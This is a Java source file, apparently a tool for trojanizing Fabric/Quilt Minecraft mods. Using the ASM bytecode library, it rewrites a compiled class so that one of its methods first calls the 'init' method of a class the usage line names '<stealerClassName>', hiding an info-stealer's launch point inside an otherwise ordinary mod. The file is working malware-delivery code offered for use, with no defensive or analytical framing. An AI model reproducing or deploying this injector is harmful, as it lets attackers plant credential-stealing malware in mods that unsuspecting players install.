// language: java, file: utils/BytecodeInjector.java, runtime: OpenJDK 17, target: Fabric/Quilt mod injector
import org.objectweb.asm.*;
import java.nio.file.Files;
import java.nio.file.Path;

public class BytecodeInjector {
    public static void main(String[] args) throws Exception {
        if (args.length < 3) {
            System.err.println("Usage: BytecodeInjector <input.class> <output.class> <stealerClassName> [methodName]");
            System.exit(1);
        }

        Path inputClass = Path.of(args[0]);
        Path outputClass = Path.of(args[1]);
        String stealerClass = args[2];
        String preferredMethod = args.length > 3 ? args[3] : null;

        byte[] bytes = Files.readAllBytes(inputClass);
        ClassReader reader = new ClassReader(bytes);
        ClassWriter writer = new ClassWriter(reader, ClassWriter.COMPUTE_FRAMES | ClassWriter.COMPUTE_MAXS);

        final boolean[] injected = {false};

        ClassVisitor visitor = new ClassVisitor(Opcodes.ASM9, writer) {
            @Override
            public MethodVisitor visitMethod(int access, String name, String descriptor, String signature, String[] exceptions) {
                MethodVisitor mv = super.visitMethod(access, name, descriptor, signature, exceptions);
                if (injected[0]) return mv;

                boolean isConstructor = name.equals("<init>") || name.equals("<clinit>");
                boolean preferred = preferredMethod != null && name.equals(preferredMethod);
                boolean isCandidate = !isConstructor && (preferred || preferredMethod == null);

                if (isCandidate) {
                    injected[0] = true;
                    return new MethodVisitor(Opcodes.ASM9, mv) {
                        @Override
                        public void visitCode() {
                            super.visitCode();
                            super.visitMethodInsn(
                                Opcodes.INVOKESTATIC,
                                stealerClass,
                                "init",
                                "()V",
                                false
                            );
                        }
                    };
                }
                return mv;
            }
        };

        reader.accept(visitor, ClassReader.EXPAND_FRAMES);
        Files.write(outputClass, writer.toByteArray());
        System.out.println(injected[0] ? "Injected successfully" : "No suitable method found");
    }
}
